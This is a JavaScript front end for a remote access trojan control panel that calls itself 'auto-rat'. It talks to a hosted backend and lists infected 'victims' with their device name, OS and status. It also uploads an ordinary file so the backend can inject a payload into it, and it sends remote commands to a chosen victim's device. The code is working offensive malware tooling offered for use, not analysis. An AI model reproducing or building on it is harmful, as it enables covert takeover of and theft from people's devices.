// Configuration
const BACKEND_URL = "https://auto-rat-backend.onrender.com"; 
const SOCKET_URL = "https://auto-rat-backend.onrender.com"; 

// DOM Elements
const themeBtn = document.getElementById('theme-btn');
const generatorSection = document.getElementById('generator');
const dashboardSection = document.getElementById('dashboard');

// Theme Toggle
if(themeBtn) {
    themeBtn.addEventListener('click', () => {
        document.body.classList.toggle('dark-mode');
        themeBtn.textContent = document.body.classList.contains('dark-mode') ? "☀️ Light Mode" : "🌙 Dark Mode";
    });
}

// Navigation Logic
function showSection(sectionId) {
    if(generatorSection) generatorSection.classList.add('hidden');
    if(dashboardSection) dashboardSection.classList.add('hidden');
    
    if(sectionId === 'generator') generatorSection.classList.remove('hidden');
    if(sectionId === 'dashboard') {
        dashboardSection.classList.remove('hidden');
        fetchVictims();
    }
}

// Socket Connection
const socket = io(SOCKET_URL);

socket.on('connect', () => {
    console.log("Connected to Backend");
    // Register as a client if on the dashboard
    socket.emit('register-client', { type: 'admin' });
});

socket.on('update-victims', () => {
    fetchVictims();
});

// Fetch Victims from Backend
async function fetchVictims() {
    try {
        const response = await fetch(`${BACKEND_URL}/victims`);
        const victims = await response.json();
        const container = document.getElementById('victims-grid');
        
        if(container) {
            container.innerHTML = '';
            victims.forEach(victim => {
                const card = document.createElement('div');
                card.className = 'victim-card';
                card.innerHTML = `
                    <h3>${victim.name || 'Unknown Device'}</h3>
                    <p><span class="status-dot ${victim.status === 'Active' ? 'active' : 'inactive'}"></span> ${victim.os || 'Unknown OS'}</p>
                    <small>Last seen: ${new Date(victim.lastSeen).toLocaleString()}</small>
                `;
                card.onclick = () => window.location.href = `control.html?id=${victim._id}`;
                container.appendChild(card);
            });
        }
    } catch (error) {
        console.error("Error fetching victims:", error);
    }
}

// Payload Generation
document.getElementById('generate-btn')?.addEventListener('click', async () => {
    const fileInput = document.getElementById('file-input');
    const progressFill = document.getElementById('progress-fill');
    const statusText = document.getElementById('status-text');
    const btn = document.getElementById('generate-btn');

    if (!fileInput.files[0]) {
        alert("Please select a file first.");
        return;
    }

    btn.disabled = true;
    let progress = 0;
    const interval = setInterval(() => {
        progress += 10;
        progressFill.style.width = `${progress}%`;
        statusText.textContent = `Injection Progress: ${progress}%`;
        if (progress >= 100) clearInterval(interval);
    }, 500);

    const formData = new FormData();
    formData.append('file', fileInput.files[0]);

    try {
        const response = await fetch(`${BACKEND_URL}/upload`, {
            method: 'POST',
            body: formData
        });
        
        if(response.ok) {
            const data = await response.json();
            alert(`Payload generated! Click OK to download.`);
            window.location.href = data.downloadUrl;
        } else {
            throw new Error("Backend error");
        }
    } catch (error) {
        alert("Failed to generate payload.");
    } finally {
        btn.disabled = false;
    }
});

// Control Page Logic
async function sendCommand(command) {
    const urlParams = new URLSearchParams(window.location.search);
    const victimId = urlParams.get('id');
    
    if(!victimId) {
        alert("No victim selected.");
        return;
    }

    try {
        const response = await fetch(`${BACKEND_URL}/commands/${victimId}`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ command })
        });
        
        if(response.ok) {
            alert(`Command '${command}' sent successfully!`);
        } else {
            alert("Failed to send command.");
        }
    } catch (error) {
        console.error(error);
    }
                                                          }
